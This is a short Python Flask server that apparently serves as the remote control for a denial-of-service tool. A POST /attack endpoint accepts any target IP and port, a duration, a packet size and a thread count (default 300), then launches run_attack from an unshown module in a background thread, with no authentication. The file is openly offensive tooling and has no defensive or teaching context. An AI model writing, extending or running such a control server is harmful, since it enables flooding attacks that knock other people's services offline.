from flask import Flask, request, jsonify
import threading
import os

app = Flask(__name__)

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "ok"}), 200

@app.route('/attack', methods=['POST'])
def attack():
    data = request.get_json() or {}
    ip = data.get('ip')
    port = data.get('port')
    duration = data.get('duration', 1200)
    size = data.get('packet_size', 1200)
    threads = data.get('threads', 300)

    if not ip or not port:
        return jsonify({"error": "ip and port required"}), 400

    def run():
        try:
            from main import run_attack
            run_attack(ip, int(port), int(duration), int(size), int(threads))
        except Exception as e:
            print(f"[Attack Error] {e}")

    threading.Thread(target=run, daemon=True).start()

    return jsonify({
        "status": "started",
        "target": f"{ip}:{port}",
        "duration": duration
    }), 200

if __name__ == '__main__':
    port = int(os.getenv('PORT', 8080))
    app.run(host='0.0.0.0', port=port)
